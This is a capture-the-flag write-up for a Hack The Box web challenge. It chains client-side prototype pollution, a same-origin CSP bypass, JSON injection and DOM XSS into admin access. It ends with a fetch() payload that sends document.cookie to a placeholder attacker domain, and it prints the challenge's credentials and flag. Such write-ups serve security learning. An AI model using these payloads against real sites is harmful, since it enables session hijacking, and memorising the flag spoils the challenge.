# Write-up Hack the system Sattracker

- **Source URL:** https://medium.com/@D4LTON/write-up-hack-the-system-sattracker-52f042be40b9?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250905083126/https://medium.com/@D4LTON/write-up-hack-the-system-sattracker-52f042be40b9
- **Fetched:** 2026-12-21
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/10094 (id 10094)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Hack The System — Bug Bounty CTF Write-up Sattrack

*You hack the system not because it’s easy… but because it dares you.*

**Difficulte :** meduim

**Description :** Welcome to the Sattrack Bug Bounty Invitational for Authorized Users! Sattrack is a premier platform dedicated to monitoring satellite data, exclusively available to our selected authorized partners. We invite you to participate in our limited bug bounty program, aimed at identifying and addressing any security vulnerabilities within our application. Your contributions are invaluable in helping us maintain the integrity and security of our services. You may use partner@rockyou.xyz:partn3r123 as a valid credentials. To ensure optimal site performance, we have established a dedicated support page at /report. Here, you can submit the URLs of any issues (non-security related) you encounter, and our admin team will promptly investigate and provide assistance. 📝 Related Bug Bounty Reports Bug Report #1 — Mermaid Prototype Pollution Bug Report #2 — Prototype Pollution Bug Report #3 — JSON Escaping

There was two ports opened in the domain, once for the **main site**, and other one for the **issues tracker site** to check if there’s any problem in specific endpoint in the website, and the website developed by **NodeJS**.

So we have the login page as you can see below

In the partner account there’s a dashboard and more 2 pages with information and other stuff, I’ve started my enumeration from the login page so when I login with wrong credentials in Admin section it have popup a wrong msg ***Invalid Email or Password***, and the URL endpoint have changed

**/login?message={“text”:”Invalid+Email+or+Password”}**


In the static analysis in the ***/login*** endpoint I’ve found this interesting JS

```
   async function startApplication() {
        const params = new URLSearchParams(window.location.search);
        const userMessage = params.get('message');
        let isValidated = false;
        let defaultConfig = { text: "" };
        try {
            const userConfig = JSON.parse(decodeURIComponent(userMessage));
            
            let config = mergeObjects(defaultConfig, userConfig);
            
            if (await validateMessage(config)) {
                isValidated = true;
            } else {
                isValidated = false;
            }
        } catch (e) {
            console.error("Error processing message:", e);
        }
        await loadScripts();
        if (isValidated) {
            console.log("Validated");
            showError(defaultConfig.text);
        } else if (!isLoaded && userMessage !== null) {
            console.log("Not validated");
            showError("Invalid message!");
        }
    }
```
This function should get the value of message parameter and reflect it into the popup wrong msg, and there is a validation method in the code.

**if (await validateMessage(config)).**


```
async function validateMessage(message) {
        const settings = window.settings.ALLOWED_MESSAGES ? window.settings : await retrieveSettings();
        if (settings.ALLOWED_MESSAGES) {
            return Object.values(settings.ALLOWED_MESSAGES).some(allowedMessage => allowedMessage === message.text) ? message : null;
        }
        return null;
 }
```
If you notice there is an object ***ALLOWED\_MESSAGES,*** if the object isn’t protected it can be vulnerable of Prototype Pollution by add *\_\_proto\_\_ ..etc*.

## STEP 1: Prototype Pollution

**/login?message={“text”:”\<imgsrc=xonerror=alert(1)>”,”\_\_proto\_\_”:{“ALLOWED\_MESSAGES”:{“0”:”\<imgsrc=xonerror=alert(1)>”}}}**


Yep we have succeeded ,but the XSS payload just reflected in the msg, it’s not working because there is [Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP) (CSP).

## STEP 2: CSP bypass

By follow the static analysis in ***/login*** endpoint, we’ve found this JS code

```
async function loadScripts() {
        console.log("Loading scripts");
        const settings = window.settings.JS_FILES ? window.settings : await retrieveSettings();
        try {
            if (settings.JS_FILES) {
                await Promise.all(Object.values(settings.JS_FILES).map(src => {
                    return new Promise((resolve, reject) => {
                        const script = document.createElement("script");
                        script.src = src;
                        script.onload = resolve;
                        script.onerror = reject;
                        document.body.appendChild(script);
                    });
                }));
            }
        } catch (error) {
            console.error("Failed to load scripts:", error);
        } finally {
            console.log("Scripts loaded");
        }
}
```
This code load any script code in the ***settings.JS\_FILES*** object in the page as an external script, but the case of CSP prevents us to fetch any external source isn’t from the same origin. 

*Note: there was a policy connect-src \* mean that the page can load any Script source from the same origin.*

Moved to do static analysis in the dashboard page in the partner account and we found this.

```
function shareData(type) {
    const data = generateRandomData(type);
    const shareUrl = window.location.origin + /partner/share?type=${type}&data=${encodeURIComponent(JSON.stringify(data))};
    
    // Show modal with share URL
    const modal = document.getElementById('shareModal');
    const content = document.getElementById('shareContent');
    content.textContent = shareUrl;
    modal.classList.remove('hidden');
    
    // Refresh Lucide icons
    lucide.createIcons();
}
```
So it get the data from the dashboard to the URL, then reflect the data in the URL into the page in *content.textContent = shareUrl;.*

This is nice we can write our XSS payload in the share endpoint and use it to let the *loadScripts() load it in /login endpoint and bypass the CSP policies because it’s from the same origin.*

**/partner/share?type={payload here}**


but the data reflect into the ***/partner/shere?type=*** as a JSON format, and we need it JS readable.

## STEP 3: JSON injection

**\”};alert(1)//**


It will be

**{“\”};alert(1)// \~ commented**


## STEP 4: DOM based XSS

The payload will look like that

**http://127.0.0.1/login?message={"text":+"test","\_proto\_":{"JS\_FILES": \[“/partner/share?type=\”};alert(1)//”\]}}**


So we can use this payload to send it to the issues tracker bot *( that accept URL only like above )* to steal the cookies of the admin account if the Set-[Cookie HTTP response header](https://owasp.org/www-community/HttpOnly) doesn’t have *HttpOnly****flag***.

## STEP 5: GET THE FLAG

**http://127.0.0.1/login?message={"text":+"test","\_proto\_":{"JS\_FILES": \[“/partner/share?type=\”};fetch(‘ATTACKER\_Domain/?exploit=’%25252Bdocument.cookie)//”\]}}**


Then we can access to the **/admin** dashboard endpoint

HTB{cl13nt\_s1d3\_pp\_4r3\_d4ng3r0us\_b9be715ac1a0e7abae138973117b053a}
